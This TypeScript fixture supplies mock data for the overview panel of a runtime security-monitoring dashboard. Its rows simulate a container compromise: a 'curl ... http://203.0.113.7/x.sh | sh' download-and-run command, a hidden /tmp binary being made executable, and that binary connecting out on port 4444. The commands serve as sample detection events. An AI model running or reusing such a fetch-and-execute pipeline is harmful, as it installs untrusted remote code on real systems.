import type { components } from '../api/generated/schema'
import { CHECKOUT, CONTAINERS, execId } from './ledger-events'

type S = components['schemas']

const BILLING = CONTAINERS[1]!.id

// One row each of Main:187-192: the time, severity, kind, command line, PID, container and policy.
type Row = [string, S['Severity'], S['Kind'], string, number, string, string]

const ROWS: Row[] = [
  ['14:02:11.482', 'critical', 'kprobe', '/tmp/.x/kworkerd --pool 203.0.113.7:4444', 52714, CHECKOUT, 'tmp-binary-connect'],
  ['14:02:11.120', 'high', 'exec', '/bin/chmod +x /tmp/.x/kworkerd', 52712, CHECKOUT, 'container-exec-watch'],
  ['14:02:10.861', 'high', 'exec', '/usr/bin/curl -fsSL http://203.0.113.7/x.sh', 52706, CHECKOUT, 'container-exec-watch'],
  ['14:02:10.855', 'medium', 'exec', '/bin/sh -c curl -fsSL http://203.0.113.7/x.sh | sh', 52699, CHECKOUT, 'container-exec-watch'],
  ['14:00:37.105', 'medium', 'exec', '/bin/bash -il', 51902, BILLING, 'container-exec-watch'],
  // Outside any container: the column reads "host".
  ['13:58:02.330', 'low', 'exec', '/usr/sbin/usermod -L deploy', 51377, '', 'shadow-write-guard'],
]

function entryOf([time, severity, kind, command, pid, container, policy]: Row, index: number): S['Entry'] {
  const space = command.indexOf(' ')
  return {
    id: `overview-${String(index + 1)}`,
    at: `2026-11-25T${time}Z`,
    node: 'lab-vm-01',
    kind,
    severity,
    process: {
      exec_id: execId(String(9_800_000_000_000 + index), pid),
      parent_exec_id: '',
      pid,
      uid: 0,
      auid: 4294967295,
      binary: command.slice(0, space),
      args: command.slice(space + 1),
      cwd: '/app',
      container_id: container,
      in_init_tree: container !== '',
      started: null,
      exited: null,
      exit_signal: '',
      exit_status: null,
      replaced_by: null,
    },
    hook: '',
    args: [],
    policy,
    tags: [],
    action: '',
    gaps: [],
    exit_signal: '',
    exit_status: null,
  }
}

/** The six newest entries of the Overview mockup, newest first: what `entries` answers for `limit: 6`. */
export const LEDGER_OVERVIEW: S['Entry'][] = ROWS.map(entryOf)
